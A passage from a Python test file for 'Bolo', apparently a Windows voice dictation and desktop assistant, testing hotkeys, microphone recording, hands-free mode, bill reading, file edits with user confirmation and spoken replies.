    bolo.recorded.extend((bolo.VK_TYPE, 0, wav) for wav in (b"five", b"six"))
    bolo.turn()
    assert [wav for _, _, wav in bolo.recorded] == [b"six", b"eight"]
    bolo.turn(), bolo.turn()
    assert typed == ["one ", "two ", "five ", "six ", "eight "], "in the order they were spoken, also when spoken while it types"
    typed.clear()
    bolo.recorded.extend((bolo.VK_TYPE, 0, wav) for wav in (b"three", b"seven"))
    bolo.turn()
    assert not typed and shown[-1] == ("problem", "Stopped.") and not bolo.recorded, "Esc while it thinks stops everything"

    bolo.recorded.extend((bolo.VK_TYPE, 0, wav) for wav in (b"nine", b"ten"))
    bolo.turn()
    assert not typed and not bolo.recorded and "Stopped typing" in shown[-1][1], "Esc while it types does too"

    def mouse_moved(*_, **__):
        raise screen.TakenOver("moved")

    dictate, api.dictate = api.dictate, mouse_moved
    bolo.recorded.extend((bolo.VK_TYPE, 0, wav) for wav in (b"nine", b"ten"))
    bolo.turn()
    assert not bolo.recorded and shown[-1] == ("problem", "moved"), "and so does the mouse"
    api.dictate = dictate

    def no_microphone(vk, label, *_):
        held.clear()
        raise OSError("Sound: no device")

    recorder.record = no_microphone
    held.add(bolo.VK_TYPE)
    bolo.recorded.append((bolo.VK_TYPE, 0, b"four"))
    bolo.turn()
    assert typed[-1] == "four " and ("problem", "Sound: no device") in shown, "the request in progress goes on"
    win.stop.clear()


def until(condition):
    for _ in range(500):
        if condition():
            break
        time.sleep(0.01)


def pretend_microphone(keys, loud=lambda now: 0.5):
    """Recording without a microphone. `keys` says for each moment which keys are down. Returns (what was shown, the pieces)."""
    clock, shown, running, pieces = [0.0], [], {}, []

    def finish(name):
        pieces.append((round(running.pop(name), 1), round(clock[0], 1)))
        return b"sound"

    def sleep(seconds):
        clock[0] += seconds
        if win.VK_ESCAPE in keys(clock[0]):
            win.stop.set()

    win.stop.clear()
    recorder.time = Reply(monotonic=lambda: clock[0], sleep=sleep)
    recorder.start, recorder.finish = lambda name: running.update({name: clock[0]}), finish
    recorder.close, recorder.loudness = lambda name: running.pop(name, None), lambda name: loud(clock[0])
    recorder.show = overlay.update = lambda text, state="done": shown.append(text)
    win.is_held = lambda vk: vk in keys(clock[0])
    return shown, pieces, running


def test_choosing_the_keys():
    before = {name: os.environ.pop(name, None) for name in keys.SETTINGS.values()}
    shown, claimed, held, used = [], [], set(), []
    bolo.show = lambda text, state="done": shown.append(text)

    def choose(action, name):
        os.environ.update(keys.choose(action, name))
        return [keys.name(action) for action in (keys.TYPE, keys.ENGLISH, keys.DO)]

    assert [keys.name(action) for action in keys.SETTINGS] == ["Right Ctrl", "F8", "F9"], "as long as nobody chooses"
    assert choose(keys.DO, "F7") == ["Right Ctrl", "F8", "F7"]
    assert choose(keys.ENGLISH, "F7") == ["Right Ctrl", "F7", "F8"], "a key that is taken swaps places"
    assert choose(keys.TYPE, "Insert") == ["Insert", "F7", "F8"]
    assert screen.is_key("f9") and not screen.is_key("f7") and not screen.is_key("ctrl+f8") and not screen.is_key("insert"), "Bolo never presses its own keys"

    win.user32 = Reply(RegisterHotKey=lambda window, name, flags, vk: claimed.append(vk) or vk != 0x76,
                       UnregisterHotKey=lambda window, vk: claimed.remove(vk), GetForegroundWindow=lambda: 7)
    bolo.claimed = set()
    bolo.claim_keys(), bolo.claim_keys()
    assert sorted(claimed) == [0x2D, 0x76, 0x77] and len(shown) == 1 and "F7" in shown[0], "it says once which key another program has"
    choose(keys.TYPE, "Right Ctrl"), choose(keys.DO, "F9")
    claimed.remove(0x76)  # it never got that one
    win.user32.RegisterHotKey = lambda window, name, flags, vk: claimed.append(vk) or True
    bolo.claim_keys()
    assert sorted(claimed) == [0x78], "the other apps get their keys back, and Right Ctrl stays free for shortcuts"

    choose(keys.DO, "F8")
    win.is_held, bolo.hush = held.__contains__, lambda: None
    recorder.record = lambda vk, label, name, *_: used.append((vk, label, name)) or held.clear() or recording()
    held.add(0x77)
    assert bolo.listen() and used == [(0x77, bolo.LABELS[keys.DO], "F8")] and bolo.recorded.pop()[:2] == (keys.DO, 7), "F8 now does what F9 did"
    held.add(0x78)
    assert not bolo.listen() and len(used) == 1, "and F9 is just a key again"
    assert "F4" not in keys.CHOICES, "Alt+F4 closes windows, for the user and for Bolo"
    os.environ[keys.SETTINGS[keys.DO]] = "Banana"
    assert keys.name(keys.DO) == "F9", "a wrong setting changes nothing"
    for name, value in before.items():
        os.environ.pop(name, None)
        if value is not None:
            os.environ[name] = value


def test_recording():
    def record(let_go, escape=1000, also=()):
        shown, pieces, running = pretend_microphone(
            lambda now: ({bolo.VK_TYPE, *also} if now < let_go else set()) | ({win.VK_ESCAPE} if now >= escape else set()))
        sound = recorder.record(bolo.VK_TYPE, "Listening…", "Right Ctrl", send=len)
        assert not running, "the microphone is free again"
        return sound, shown[-1], pieces

    assert record(2) == (b"sound", "Listening…", [(0, 2)])
    assert record(0.1)[0] is None and "Too short" in record(0.1)[1]
    sound, text, pieces = record(14)
    assert sound == b"sound" and text == "Listening…" and pieces == [(0, 14)]
    sound, text, pieces = record(70)
    assert sound == [5, 5, 5] and text == "Listening… 1:10. Let go to finish.", "a long hold goes on, in pieces"
    assert max(end - start for start, end in pieces) < 28.2 and pieces[-1][1] == 70
    assert all(abs(a[1] - b[0]) < 0.1 for a, b in zip(pieces, pieces[1:])), "nothing is missing"
    sound, text, pieces = record(400)
    assert 300 <= pieces[-1][1] < 301 and "let go" in text.lower(), "at the limit it says so, and keeps what it heard"
    assert record(40, escape=5)[:2] == record(40, escape=35)[:2] == (None, "Cancelled."), "Esc cancels at any time"
    assert record(320, escape=310)[:2] == (None, "Cancelled."), "also after the limit"
    assert len(record(60, also=[1])[0]) == 3, "a click while the key is held is no shortcut"
    pretend_microphone(lambda now: {bolo.VK_TYPE} if now < 60 else set(), lambda now: 0.6 if now < 5 else 0.0)
    assert len(recorder.record(bolo.VK_TYPE, "x", "Right Ctrl", send=len)) == 4, "whoever holds the key may think for a while"
    pretend_microphone(lambda now: {bolo.VK_TYPE} if now < 40 else set())
    assert recorder.record(bolo.VK_TYPE, "x", "Right Ctrl") == b"sound", "the speech test wants one recording"
    assert record(0.1, also=[0x43])[:2] == (None, "Ready."), "Ctrl+C with the right Ctrl key is not a tap"
    win.stop.clear()


def test_choosing_a_microphone():
    plugged, said = ["Microphone (ManyCam Virtual Mic", "Headset (Buds)"], []
    recorder.microphones, recorder.mci = lambda: plugged, said.append
    recorder.default_microphone = lambda: plugged[0]
    before = os.environ.pop("BOLO_MIC", None)
    assert recorder.microphone() == plugged[0] and recorder.missing() is None
    recorder.start("bolo")
    assert not any("input" in line for line in said), "Windows decides until the user does"
    os.environ["BOLO_MIC"] = "Headset (Buds)"
    said.clear(), recorder.start("bolo")
    assert "set bolo input 1" in said and said[-1] == "record bolo" and recorder.microphone() == "Headset (Buds)"
    plugged.insert(0, "Webcam")
    said.clear(), recorder.start("bolo")
    assert "set bolo input 2" in said, "it goes by the name, because the numbers change"
    del plugged[2]
    said.clear(), recorder.start("bolo")
    assert not any("input" in line for line in said) and recorder.microphone() == "Webcam" and recorder.missing() == "Headset (Buds)"
    shown, *_ = pretend_microphone(lambda now: {bolo.VK_TYPE} if now % 10 < 2 else set())
    recorder.record(bolo.VK_TYPE, "Listening…", "Right Ctrl", send=len)
    assert "Headset (Buds)" in shown[0] and "Webcam" in shown[0], "it says which one it uses instead"
    plugged.append("Headset (Buds)")
    assert recorder.missing() is None and "Headset (Buds)" in recorder.no_sound()

    for loud, result in ((0.5, "hear you"), (0.0, "no sound")):
        shown, _, running = pretend_microphone(lambda now: set(), lambda now, loud=loud: loud)
        recorder.try_out()
        assert result in shown[-1] and not running, "trying it out leaves nothing behind"
    pretend_microphone(lambda now: set())

    def in_use(name):
        raise OSError("Sound: in use")

    recorder.start = in_use
    recorder.try_out()
    del os.environ["BOLO_MIC"]
    if before is not None:
        os.environ["BOLO_MIC"] = before


def test_hands_free():
    def record(end, loud=lambda now: 0.5, escape=1000, second=0.2, also=(), **options):
        """Two taps, talk, and a third tap at `end`."""
        shown, pieces, running = pretend_microphone(
            lambda now: ({bolo.VK_TYPE, *also} if now < 0.1 or second <= now < second + 0.1 or end <= now < end + 0.1 else set())
            | ({win.VK_ESCAPE} if now >= escape else set()), loud)
        sent = recorder.record(bolo.VK_TYPE, "Listening…", "Right Ctrl", send=lambda wav: len(pieces), **options)
        assert not running and (escape < 1000 or not win.is_held(bolo.VK_TYPE)), "the microphone and the key are free again"
        return sent, pieces, shown

    sent, pieces, shown = record(10)
    assert sent == [1] and pieces == [(0, 10)], "the words during the taps are kept too"
    assert "Listening… 0:09. Tap Right Ctrl to finish." in shown and len(shown) < 14, "it counts the seconds"
    sent, pieces, _ = record(120)
    assert sent == [1, 2, 3, 4, 5] and max(end - start for start, end in pieces) < 28.2, "without a pause it cuts in time"
    assert all(abs(a[1] - b[0]) < 0.1 for a, b in zip(pieces, pieces[1:])) and pieces[-1][1] == 120, "nothing is missing"
    pauses = lambda now: 0.02 if now % 10 > 9 else 0.6  # noqa: E731
    _, pieces, _ = record(60, pauses)
    assert [round(end) for _, end in pieces] == [19, 39, 59, 60]
    assert all(end % 10 > 9.3 for _, end in pieces[:-1]), "it cuts in the pauses"
    _, pieces, _ = record(1000, lambda now: 0.6 if now < 5 else 0.05)
    assert 24.5 < pieces[-1][1] < 25.6, "it stops by itself when nobody talks"
    assert 300 <= record(1000)[1][-1][1] < 301, "and after five minutes"
    assert record(100, escape=50)[0] is None and record(100, may_go_on=lambda: False)[0] is None
    assert record(10, second=0.8)[0] is None, "two slow taps are two taps"
    for other in (0x43, 0x25, 1):
        assert record(10, also=[other])[0] is None, "and Ctrl+C, Ctrl+Left or Ctrl+click twice is just that"
    shown, pieces, _ = pretend_microphone(lambda now: {bolo.VK_TYPE} if now < 0.1 or 0.2 <= now < 40 else set())
    assert recorder.record(bolo.VK_TYPE, "x", "Right Ctrl", send=len) == [5, 5] and pieces == [(0, 28), (28, 40)], "a slip, then a long hold"
    shown, pieces, _ = pretend_microphone(lambda now: {bolo.VK_TYPE} | ({0x56} if now > 0.25 else set()) if now < 0.1 or 0.2 <= now < 0.4 else set())
    assert recorder.record(bolo.VK_TYPE, "x", "Right Ctrl", send=len) is None and not pieces, "a tap, then Ctrl+V"
    shown, pieces, _ = pretend_microphone(lambda now: {bolo.VK_TYPE, 0x43} if now < 0.1 else {bolo.VK_TYPE} if 0.2 <= now < 0.4 else set())
    assert recorder.record(bolo.VK_TYPE, "x", "Right Ctrl", send=len) is None, "Ctrl+C, then a tap"
    asked = iter([True, False])
    assert record(100, may_go_on=lambda: next(asked))[0] is None, "in a password field later on"

    def broken(*_):
        raise OSError("Sound: device is gone")

    for part in ("start", "finish"):
        shown, pieces, running = pretend_microphone(lambda now: {bolo.VK_TYPE} if now < 0.1 or 0.2 <= now < 0.3 else set())
        calls = iter([getattr(recorder, part), broken])
        setattr(recorder, part, lambda name: next(calls)(name))
        sent = recorder.record(bolo.VK_TYPE, "x", "Right Ctrl", send=len)
        assert sent[0] == 5 and "gone" in str(sent[-1].exception()), "what was said before still arrives"
    win.stop.clear()


def test_hands_free_requests():
    done, shown, held, sent = [], [], set(), []
    quiet, field = recording(peak=0), [FIELD]

    def record(vk, label, key_name, may_go_on, send):
        held.clear()
        return [send(piece) for piece in pieces] if may_go_on() else None

    def dictate(wav, words, english=False):
        time.sleep(0.05 if len(sent) == 0 else 0)  # the first answer comes last
        sent.append(wav)
        return names[wav]

    pieces = [recording(seconds=1), quiet, recording(seconds=2)]
    names = {pieces[0]: "First part.", pieces[2]: "Second part."}
    recorder.record, api.dictate, api.hear = record, dictate, lambda wav, terms: (names[wav], "ta-IN")
    win.is_held, win.process_id, ui.focused = held.__contains__, lambda window: 0, lambda: field[0]
    bolo.write, bolo.do = lambda text, window: ("done", done.append(text) or text), lambda text, window: ("done", done.append(text) or text)
    bolo.show = lambda text, state="done": shown.append((state, text))

    def say(vk):
        done.clear(), sent.clear(), held.add(vk), bolo.turn()
        return done

    assert say(bolo.VK_TYPE) == ["First part. Second part."] and quiet not in sent, "in order, in one go, without the silent piece"
    assert say(bolo.VK_DO) == ["First part. Second part."], "a long request is one request"
    names[pieces[0]] = ""
    assert say(bolo.VK_TYPE) == ["Second part."]
    names[pieces[2]] = ""
    assert not say(bolo.VK_TYPE) and shown[-1] == ("problem", "I heard nothing.")
    pieces[:] = [quiet]
    assert not say(bolo.VK_TYPE) and "muted" in shown[-1][1]
    pieces[:], field[0] = [recording(seconds=1)], FIELD._replace(password=True)
    assert not say(bolo.VK_TYPE) and not sent and "password" in shown[-1][1], "nothing is sent, not even a piece"

    pieces[:], field[0] = [recording(seconds=n) for n in (1, 2, 3)], FIELD
    names.update(zip(pieces, ("One.", None, "Three.")))
    api.dictate = lambda wav, words, english=False: names[wav] or 1 / 0
    api.hear = lambda wav, terms: (names[wav] or 1 / 0, "ta-IN")
    assert say(bolo.VK_TYPE) == ["One. [...] Three."] and "part is missing" in shown[-1][1], "one lost piece doesn't lose the rest"
    assert not say(bolo.VK_DO) and shown[-1][0] == "problem", "but half a request isn't carried out"
    names.update(dict.fromkeys(pieces))
    assert not say(bolo.VK_TYPE) and shown[-1][0] == "problem"

    recorder.record, field[0] = lambda *_: held.clear() or recording(), FIELD
    held.add(bolo.VK_TYPE)
    assert bolo.sarvam(lambda: until(lambda: bolo.recorded) or "planned") == "planned" and bolo.recorded, "it also listens while Sarvam plans"
    bolo.recorded.clear()
    try:
        bolo.sarvam(lambda: win.stop.set() or time.sleep(0.2))
        raise AssertionError("Esc didn't end the wait")
    except screen.Stopped:
        win.stop.clear()


def test_full_screen():
    screen_size, front = (0, 0, 2560, 1440), {"style": 0x16CF0000, "class": "Chrome_WidgetWin_1", "rect": (0, 0, 2560, 1440)}
    win.window_rect, win.window_class = lambda window: front["rect"], lambda window: front["class"]
    win.user32 = Reply(GetWindowLongW=lambda window, index: front["style"])
    assert not win.is_full_screen(1, screen_size), "maximized, with a taskbar that hides"
    front["style"] = 0x16000000
    assert win.is_full_screen(1, screen_size), "a film"
    front["class"] = "Progman"
    assert not win.is_full_screen(1, screen_size), "the desktop"
    front.update({"class": "x", "rect": (0, 0, 800, 600)})
    assert not win.is_full_screen(1, screen_size)


def test_learned_words():
    with tempfile.TemporaryDirectory() as folder:
        api.home = lambda: Path(folder)
        names = Path(folder) / "names.txt"
        assert apps.corrected("Byju came") == "Byju came", "nothing learned yet"
        assert apps.learn("Byju", "Baiju") and names.read_text(encoding="utf-8") == "Byju -> Baiju\n"
        names.write_text("# mine\nAmma = 98765 43210\nByju -> Baiju", encoding="utf-8-sig")
        assert apps.learn("கெவின்", "Kavin") and apps.learn(" byju ", "Baiju R") and apps.learn("Mama", "Amma")
        assert names.read_text(encoding="utf-8").splitlines() == [
            "# mine", "Amma = 98765 43210", "கெவின் -> Kavin", "byju -> Baiju R", "Mama -> Amma"], "one correction for each word"
        assert apps.corrected("BYJU, Byju-க்கு சொல்லு. Byjus") == "Baiju R, Baiju R-க்கு சொல்லு. Byjus", "whole words only"
        assert apps.corrected("கெவின் வந்தான், கெவின்ஸ்") == "Kavin வந்தான், கெவின்ஸ்", "also in Indian scripts"
        assert list(apps.people()) == ["amma", "kavin", "baiju r"], "the right spelling goes to Sarvam, the wrong one doesn't"
        assert apps.person("Amma").phone == "919876543210", "a correction doesn't cost Amma her number"
        for wrong, right in (("", "x"), ("x", ""), ("x", "x"), ("a\nb", "c"), ("x" * 65, "y"), ("a", "b # c"), ("a = b", "c"), ("a", "98765 43210"),
                             ("a", "me@example.com"), ("a -> b", "c"), ("...", "c")):
            assert not apps.learn(wrong, right), (wrong, right)
        assert apps.learn("byju raj", "Biju Raj") and apps.corrected("Byju Raj, Byju") == "Biju Raj, Baiju R", "the longer one first"
        names.write_text("பிரபா\nअनिल = 98765 43210\n", encoding="utf-16")  # Notepad's "Unicode"
        assert apps.learn("Byju", "Baiju") and names.read_text(encoding="utf-8") == "பிரபா\nअनिल = 98765 43210\nByju -> Baiju\n"
        names.write_text("José\n", encoding="cp1252")
        try:
            apps.learn("Byju", "Baiju")
            raise AssertionError("it can't be read without losing letters")
        except OSError as error:
            assert "UTF-8" in error.strerror and names.read_text(encoding="cp1252") == "José\n", "left alone"
        names.write_text("Byju -> Baiju\n", encoding="utf-8")
        assert apps.learn("iphone", "iPhone") and apps.corrected("my iphone") == "my iPhone", "only the capitals may differ"
        assert apps.learn("back", r"C:\1") and apps.corrected("back") == r"C:\1", "taken literally"


def test_corrected_speech():
    apps.corrected = lambda text: text.replace("Byju", "Baiju")
    seen = []
    api.dictate, api.hear = lambda *_, **__: "Byju is here", lambda *_: ("search Byju", "en-IN")
    bolo.write, bolo.do = lambda text, window: ("done", seen.append(text)), lambda text, window: ("done", seen.append(text) or text)
    bolo.show, bolo.talk, win.process_id = lambda *_: None, lambda *_: None, lambda window: 0
    bolo.handle(bolo.VK_TYPE, 1, b""), bolo.handle(bolo.VK_DO, 1, b""), bolo.handle(bolo.VK_DO, 1, "about Byju's")
    assert seen == ["Baiju is here", "search Baiju", "about Byju's"], "what the user typed stays as it is"


def test_paper_figures():
    bill = ("மொத்தம்: ரூ. 1,606.50\nகடைசி தேதி: 05/01/2027 Rs. 75,000 on 09-01-2027, ₹2,350 by 8 जनवरी 2027 or December 14, 2026. "
            "-₹50.00 off, 120 rupees, again ₹2,350. Phone 04-221-7785, 98765 43210, no 04/221/7785, ₹१२०")
    assert paper.figures(bill) == ["ரூ. 1,606.50", "05/01/2027", "Rs. 75,000", "09-01-2027", "₹2,350", "8 जनवरी 2027", "December 14, 2026",
                                   "-₹50.00", "120 rupees", "₹120"]
    assert paper.figures("Clause 12 of 2019, page 3") == []
    assert paper.figures("Loan of ₹2 lakh, Rs. 1.5 crore, ரூ. 3 லட்சம், ₹5 करोड़ है, Fee ₹500¹, Total-₹70, ₹8 lakhpati") == [
        "₹2 lakh", "Rs. 1.5 crore", "ரூ. 3 லட்சம்", "₹5 करोड़", "₹500", "₹70", "₹8"]
    text = "Pay Rs. 1,606.50 by 05/01/2027, 5:30. Then 03.12.2026 and 6.6% of 1,20,000"
    assert not paper.invented("Pay 1606.50 by January 5, 2027 at 5.30. 3 December 2026, 6.6%, 120000", text)
    assert paper.invented("Pay 1,660 in 15 days", text) == [15, 1660]
    assert paper.invented("Pay 12.50", "Pay ₹50 before 12 January") == [12.5]


def test_paper_pages():
    page, tree = b"<< /Type /Page /Parent 1 0 R >>", b"<< /Type /Pages /Count 2 >>"
    assert paper.pages(tree + page + b"<</Type/Page>>") == 2
    assert paper.pages(b"<< /Type /ObjStm /N 3 >>\nstream\r\n" + zlib.compress(tree + page * 3) + b"\nendstream") == 3
    assert paper.pages(b"%PDF nothing to count") is None and paper.pages(b"/ObjStm stream\nbroken") is None


def test_paper():
    asked, sent, answers, found = [], [], [], ("Bill 77. Pay ₹892.82 by 30/12/2026.", 0)

    def ask(call, *values, **options):
        sent.append(values)
        return found if call is api.read_paper else answers.pop(0)

    win.confirm, paper.show, answer = lambda question, window: asked.append(question) or answer[0], lambda *_: None, [False]
    before = os.environ.pop("BOLO_LANGUAGE", None)
    with tempfile.TemporaryDirectory() as folder:
        photo, long, odd = (Path(folder) / name for name in ("my bill.JPG", "long.pdf", "odd.pdf"))
        photo.write_bytes(b"x"), long.write_bytes(b"/Type /Page " * 6), odd.write_bytes(b"%PDF")
        assert paper.explain(photo, ask)[0] == "problem" and not sent, "No means nothing is sent"
        assert "1 page, about ₹0.55" in asked[0] and "my bill.JPG" in asked[0]
        answer[0] = True
        for wrong, word in ((long, "6 pages"), (Path(folder) / "note.txt", "PDF"), (Path(folder) / "gone.png", "open")):
            state, text, _ = paper.explain(wrong, ask)
            assert state == "problem" and word in text and not sent and len(asked) == 1, wrong
        answers[:] = ["It asks for ₹892.82\nby 30/12/2026."]
        assert paper.explain(photo, ask) == ("say", "It asks for ₹892.82 by 30/12/2026.\nOn the paper: ₹892.82 · 30/12/2026", "en-IN")
        assert sent[0][1:] == (".jpg", "image/jpeg"), "the file's name stays here"
        os.environ["BOLO_LANGUAGE"] = "ta-IN"
        answers[:], sent[:] = ["Pay ₹982.82.", "Pay ₹892.82."], []
        assert paper.explain(photo, ask)[1:] == ("Pay ₹892.82.\nOn the paper: ₹892.82 · 30/12/2026", "ta-IN")
        assert "Tamil" in sent[1][1] and "982.82" in sent[2][2], "it gets one chance to correct a wrong number"
        answers[:] = ["Pay ₹982.82.", "Pay ₹982.82."]
        assert "can't find this on the paper: 982.82" in paper.explain(photo, ask)[1]
        answers[:] = [""]
        assert paper.explain(photo, ask)[0] == "problem"
        assert paper.explain(photo, lambda *_, **__: (" ", 0))[0] == "problem"
        found, answers[:] = (" ".join(f"₹{n}" for n in range(1, 60)) + " x" * paper.MOST_LETTERS, 1), ["Fine."]
        lines = paper.explain(photo, ask)[1].splitlines()
        assert "first part" in lines[1] and "1 page" in lines[2] and lines[3].endswith("₹40 · and 19 more"), "it says what is missing"
        answers[:] = ["Fine."]
        paper.explain(odd, ask)
        assert "At most ₹10" in asked[-1]
    os.environ.pop("BOLO_LANGUAGE", None)
    if before is not None:
        os.environ["BOLO_LANGUAGE"] = before


def test_working_on_a_file():
    from docx import Document
    from openpyxl import Workbook, load_workbook
    from openpyxl.chart import BarChart

    asked, replies, sent = [], [], []

    def ask(call, model, system, user, **_):
        sent.append(user)
        return replies.pop(0)

    def work(path, reply, yes=True):
        asked.clear(), sent.clear()
        replies[:] = reply if isinstance(reply, list) else [reply]
        return files.work(path, "do it", ask, lambda question: asked.append(question) or yes)

    with tempfile.TemporaryDirectory() as folder:
        folder = Path(folder)
        note = folder / "note.txt"
        note.write_bytes("See you Monday.\r\n".encode())
        assert work(note, '["replace","Monday","Friday"]', yes=False)[0] == "problem" and note.read_bytes() == b"See you Monday.\r\n"
        assert len(list(folder.iterdir())) == 1, "a no leaves nothing behind"
        assert work(note, '["replace","Monday","புதன்"]')[0] == "done" and note.read_text("utf-8") == "See you புதன்.\n"
        backup = next(p for p in folder.iterdir() if p != note)
        assert "before Bolo" in backup.name and backup.read_bytes() == b"See you Monday.\r\n" and "Monday" in asked[0]
        assert work(note, '["add","rice\\ndal"]')[0] == "done" and note.read_bytes().endswith(b"\r\nrice\r\ndal")
        assert work(note, ['["rewrite","Make it politer"]', "Politer."])[0] == "done" and note.read_text() == "Politer." and "Sarvam" in asked[0]
        assert work(note, ['["rewrite","Make it politer"]'], yes=False)[0] == "problem" and len(sent) == 1, "the text isn't sent without a yes"
        for bad in ("no", "[]", '["delete"]', '["unsupported"]', '["replace","nowhere","x"]', '["add",5]', '["whole"]', '["rewrite"]'):
            assert work(note, bad)[0] == "problem" and not asked and note.read_text() == "Politer.", bad
        replies[:] = ['["add","mine"]']
        assert files.work(note, "x", ask, lambda _: note.write_text("theirs") or True)[0] == "problem" and note.read_text() == "theirs"
        assert not list(folder.glob("~bolo-*"))

        trip = folder / "trip.docx"
        document = Document()
        document.add_paragraph("First Monday")
        document.add_paragraph("")
        document.add_paragraph("Second")
        document.save(trip)
        assert work(trip, '["bold",2]')[0] == "done" and Document(trip).paragraphs[2].runs[0].bold, "empty lines don't count"
        assert work(trip, '["title","Trip plan"]')[0] == "done" and Document(trip).paragraphs[0].text == "Trip plan"
        assert work(trip, '["replace","Monday","Friday"]')[0] == "done" and Document(trip).paragraphs[1].text == "First Friday"
        assert work(trip, '["bold",9]') == ("problem", "It has 3 paragraphs.")

        shop = folder / "shop.xlsx"
        book = Workbook()
        for row in (["Item", "Price"], ["Pen", 20], ["Desk", 5400], ["Lamp", 899.5]):
            book.active.append(row)
        book.active["D9"].number_format = "0.00"  # only formatted, not filled
        book.save(shop)
        before = shop.read_bytes()
        assert work(shop, '["most","price"]') == ("say", "Desk: 5,400") and "Columns: Item, Price" in sent[0] and "Desk" not in sent[0]
        assert work(shop, '["total","Price"]') == ("say", "Total of Price: 6,319.5")
        assert work(shop, '["find","lamp",["Price"]]') == ("say", "Lamp: Price 899.5")
        assert work(shop, '["find","Sofa",["Price"]]')[0] == work(shop, '["total","Item"]')[0] == "problem" and shop.read_bytes() == before
        assert work(shop, '["add",["=1+1",3]]')[0] == "problem", "no formulas from a model"

        book = Workbook()
        for row in (["Item", "Price"], ["Pen", 20], ["Desk", 5400], ["Lamp", 899.5]):
            book.active.append(row)
        book.save(shop)
        assert work(shop, '["sort","Price","down"]')[0] == "done"
        assert [row[0] for row in load_workbook(shop).active.values] == ["Item", "Desk", "Lamp", "Pen"]
        assert work(shop, '["add",["Fan",2899]]')[0] == "done" and list(load_workbook(shop).active.values)[-1] == ("Fan", 2899)
        book.active.add_chart(BarChart(), "E5")
        book.save(shop)
        before = shop.read_bytes()
        assert "charts" in work(shop, '["add",["Fan",2899]]')[1] and shop.read_bytes() == before and not asked
        shop.write_bytes(b"not a workbook")
        assert work(shop, '["most","Price"]')[0] == "problem"


def test_a_file_is_for_one_request():
    shown, done, worked = [], [], []
    bolo.show, bolo.talk = lambda *message: shown.append(message), lambda *_: None
    bolo.do = lambda request, window: done.append(request) or ("done", "x")
    files.work = lambda path, request, ask, confirm: worked.append((path.name, request)) or ("say", "Desk")
    win.process_id, win.user32 = lambda window: 0, Reply(GetForegroundWindow=lambda: 1)
    bolo.handle(bolo.VK_DO, 1, Path("shop.xlsx"))
    assert "shop.xlsx" in shown[-1][0]
    bolo.handle(bolo.VK_DO, 1, "what costs most")
    bolo.handle(bolo.VK_DO, 1, "open brave")
    assert worked == [("shop.xlsx", "what costs most")] and done == ["open brave"]


def test_paper_request():
    shown, spoken = [], []
    paper.explain = lambda path, ask: ("say", "Pay it.\nOn the paper: ₹5", "ta-IN")
    bolo.show, bolo.talk = lambda *message: shown.append(message), lambda *words: spoken.append(words)
    bolo.handle(bolo.VK_DO, 1, Path("bill.png"))
    assert shown[-1] == ("Pay it.\nOn the paper: ₹5", "say") and spoken == [("Pay it.", "ta-IN")]


def test_what_is_said_aloud():
    spoken, looked = [], []
    bolo.show, bolo.talk, bolo.stay = lambda *_: None, lambda *words: spoken.append(words), lambda commands, *_: commands
    win.process_id, win.front, win.program, win.user32 = lambda window: 0, lambda: 1, lambda window: "chrome", Reply(GetForegroundWindow=lambda: 1)
    apps.installed, apps.start, apps.open_url = lambda: INSTALLED, lambda *_: None, lambda *_: None
    bolo.write, bolo.may_visit, screen.off_limits = lambda text, window: ("done", text), lambda *_: True, lambda window: None
    bolo.press, bolo.scroll, bolo.keep_listening = lambda *_: ("done", "undo"), lambda *_: ("done", "scroll"), lambda: None
    screen.run = lambda request, launch, history=(): looked.append(request) or ("done", "Draft save ஆயிடுச்சு.")

    def said(request, *commands, heard=None):
        spoken.clear()
        bolo.plan = lambda *_: list(commands)
        api.hear = lambda *_: (request, heard)
        bolo.handle(bolo.VK_DO, 1, recording() if heard else request)
        return spoken[0] if spoken and spoken[0][0] else None

    assert said("please do it", ("look",)) == ("Draft save ஆயிடுச்சு.", "ta-IN"), "what it did"
    assert said("where is Delhi now", ("say", "In India."), heard="ta-IN") == ("In India.", "ta-IN")
    assert said("बता दो", ("say", "ती इथे आहे."), heard="mr-IN") == ("ती इथे आहे.", "mr-IN"), "Marathi isn't Hindi"
    for commands in ([("open", "word")], [("type", "My private message.")]):
        words = {said("please do it", *commands)[0] for _ in range(9)}
        assert words == set(bolo.DONE), "never the steps or the user's own message, and not always the same words"
    apps.people = lambda: {"amma": apps.Person("Amma", "919876543210", "")}
    assert said("whatsapp Amma", ("whatsapp", "Amma", "Hi"))[0] == "Check the message, then press send yourself.", "what is left to do"
    assert said("undo that") is None and said("scroll down") is None, "no chatter for small things"
    screen.run = lambda *_, **__: ("problem", "I can't see that.")
    assert said("please do it", ("look",)) == ("I can't see that.", "en-IN")
    api.dictate = lambda *_, **__: "Secret."
    spoken.clear()
    bolo.handle(bolo.VK_TYPE, 1, recording())
    assert not spoken, "dictation is never read aloud"


def test_messages_in_windows_are_english():
    asked = []
    win.front, win.program, bolo.stay = lambda: 1, lambda window: "chrome", lambda commands, *_: commands
    win.process_id, win.user32 = lambda window: 0, Reply(GetForegroundWindow=lambda: 1)
    bolo.show, bolo.plan = lambda *_: None, lambda *_: [("look",)]
    screen.run = lambda request, launch, history=(): asked.append(request) or ("done", "ok")
    bolo.do("message-ல நாளைக்கு meeting இருக்குன்னு எழுது", 1), bolo.do("message-ல நாளைக்கு meeting-னு தமிழ்ல எழுது", 1)
    assert asked == ["message-ல நாளைக்கு meeting இருக்குன்னு எழுது\n(" + f"{bolo.IN_ENGLISH} {bolo.ANSWER_ME})", "message-ல நாளைக்கு meeting-னு தமிழ்ல எழுது"]


def test_voice():
    used, refused = [], []

    def convert(**options):
        used.append(options["model"])
        if options["model"] in refused:
            raise ApiError(status_code=refused[-1], body="no")
        return Reply(audios=["AAAA"])

    api.client, before = Reply(text_to_speech=Reply(convert=convert)), list(api.SPEAKS)
    pro, flash = api.SPEAKS
    assert api.speak("Done.", "ta-IN") == b"\0\0\0" and used == [pro]
    refused[:] = [pro, 429]
    assert api.speak("Done.", "ta-IN") and used[1:] == [pro, flash], "busy: the other model speaks"
    refused[:] = [pro, 422]
    api.speak("Done.", "ta-IN"), api.speak("Done.", "ta-IN")
    assert used[3:] == [pro, flash, flash], "an account without Pro is asked only once"
    refused[:] = [flash, 401]
    try:
        api.speak("Done.", "ta-IN")
        raise AssertionError("both refused")
    except ApiError:
        api.SPEAKS[:] = before


def test_choosing_a_voice():
    used, before = [], os.environ.pop("BOLO_SPEAKER", None)
    api.client = Reply(text_to_speech=Reply(convert=lambda **options: used.append((options["speaker"], options["pace"])) or Reply(audios=["AAAA"])))
    for name in (None, "Shubh, calm", "Nobody"):
        if name:
            os.environ["BOLO_SPEAKER"] = name
